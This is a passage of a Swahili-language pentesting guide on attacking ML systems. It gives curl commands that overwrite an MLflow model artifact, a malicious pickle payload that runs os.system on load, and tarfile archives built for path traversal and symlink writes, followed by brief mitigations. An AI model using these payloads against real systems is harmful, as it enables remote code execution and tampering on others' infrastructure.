Mnyororo unaofaa ni **ruhusa ya kuandika kifaa → badilisha pickle → fanya mtumiaji wa makisio aipakie upya**. Kwa jaribio linalotumia mzizi wa `mlflow-artifacts:/...` kupitia proksi, orodhesha njia za jaribio, uendeshaji na kifaa cha modeli. Seva ya ufuatiliaji hutoa `GET` na `PUT` kwenye `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Kipunguzaji rahisi kinaweza kutekeleza amri mara tu mtumiaji anapoondoa msimbo wa kifaa kwenye pickle. Kutengeneza mzigo kwa kutumia toleo la Python lililotajwa kwenye `MLmodel` huepusha matatizo ya uoanifu.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Anzisha operesheni **inayopakia modeli iliyopo**, kama vile ubashiri, upimaji au uwekaji. Usifundishe modeli upya kwanza kwa sababu mafunzo yanaweza kubadilisha kifaa hasidi na kuweka modeli mpya. Hitilafu ya programu haikanushi unyonyaji: kipunguzaji hurejesha hali ya kutoka ya nambari kamili ya amri badala ya modeli inayoweza kutumika. Anza na athari inayoonekana, kama vile ICMP au mwito wa HTTP, kisha ibadilishe na mzigo wa mwisho.<sup>[[20]](#references)</sup>

Wakati wa tathmini, tofautisha ruhusa ya kuunda uendeshaji na ruhusa ya kubadilisha vifaa vya uendeshaji mwingine. Kagua uthibitishaji na ruhusa za kusasisha kwa kila uendeshaji, chunguza marekebisho yasiyotarajiwa ya `python_model.pkl`, na chukulia asili na uadilifu wa modeli kuwa sehemu ya mpaka wa utekelezaji. Msimbo wa sasa wa MLflow pia unaunga mkono kuweka `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` na unapendekeza vifaa vya models-from-code badala ya kupakia data ya cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Seva za modeli zilizo wazi na miundombinu ya ML

Kupakia modeli hasidi si njia pekee ya kutekeleza msimbo kwenye miundombinu ya ML. API za kutuma kazi, vituo vya kuthibitisha msimbo na upakuaji wa modeli kutoka kwenye sajili za huduma za AI zinazojisimamia vinaweza kusababisha utekelezaji wa msimbo bila faili yoyote ya modeli. Tazama [Huduma za AI Zinazojisimamia Zilizo Wazi](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Miundo hadi Path Traversal

Kama ilivyoelezwa katika [**chapisho hili la blogu**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), miundo mingi ya modeli inayotumiwa na mifumo tofauti ya AI hutegemea hifadhi za kumbukumbu, kwa kawaida `.zip`. Kwa hivyo, huenda ikawezekana kutumia vibaya miundo hii kutekeleza mashambulizi ya upitishaji wa njia, na hivyo kuruhusu kusoma faili zozote kutoka kwenye mfumo ambamo modeli inapakiwa.<sup>[[16]](#references)</sup>

Kwa mfano, kwa kutumia msimbo ufuatao unaweza kuunda modeli ambayo itaunda faili katika saraka ya `/tmp` itakapopakiwa:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Au, kwa kutumia msimbo ufuatao unaweza kuunda modeli ambayo itaunda kiungo cha mfano kuelekea saraka ya `/tmp` itakapopakiwa:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Uchunguzi wa kina: Uondoaji wa usimbuaji wa .keras na uwindaji wa vifaa vya unyonyaji

Kwa mwongozo mahususi kuhusu mambo ya ndani ya .keras, RCE kupitia safu ya Lambda, suala la uingizaji holela katika matoleo ya ≤ 3.8, na ugunduzi wa vifaa vya unyonyaji baada ya marekebisho ndani ya orodha ya ruhusa, tazama:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Blogu ya OffSec – "CVE-2024-12029 – Uondoaji wa usimbuaji wa data isiyoaminika katika InvokeAI"](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Commit ya marekebisho ya InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Hati za moduli ya Metasploit ya Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – mambo ya usalama ya torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [Blogu ya ZDI – CVE-2025-23298: Kupata utekelezaji wa msimbo wa mbali katika NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Taarifa ya ushauri ya ZDI: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Commit ya marekebisho ya Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Kipakiaji hatari kabla ya marekebisho (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [Uthibitisho wa dhana wa checkpoint hasidi (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Kipakiaji baada ya marekebisho (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transfoma za Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Utekelezaji wa msimbo wa mbali kwa kutumia miundo na maktaba za kisasa za AI/ML](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Hati za Hydra instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Commit ya orodha ya vizuizi ya Hydra (onyo kuhusu RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Utafiti wa Check Point – Kutoka SQLi hadi RCE: Kutumia vibaya Checkpointer ya LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Kugeuza hitilafu za Archive Slip kuwa zawadi kubwa za AI/ML](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Taarifa ya ushauri ya Snyk na uthibitisho wa dhana wa PyFunc – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Chanzo cha MLflow – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [API ya REST ya MLflow – sehemu za mwisho za kupakua na kupakia vizalia](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Uainishaji wa mbinu za kukwepa kichanganuzi tuli cha Binarly MLTracer](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – Ugunduzi wa miundo hasidi kwa MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Utekelezaji wa hifadhi ya PyTorch `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Ramani ya uoanifu ya CPython pickle `find_class`](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Ramani ya uingizaji ya CPython `_compat_pickle`](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [API ya torch.load ya PyTorch](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Moduli ya ufikiaji wa HTTP wa Nginx: kanuni za ruhusu/kataa zinazotumika kwa mara ya kwanza](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
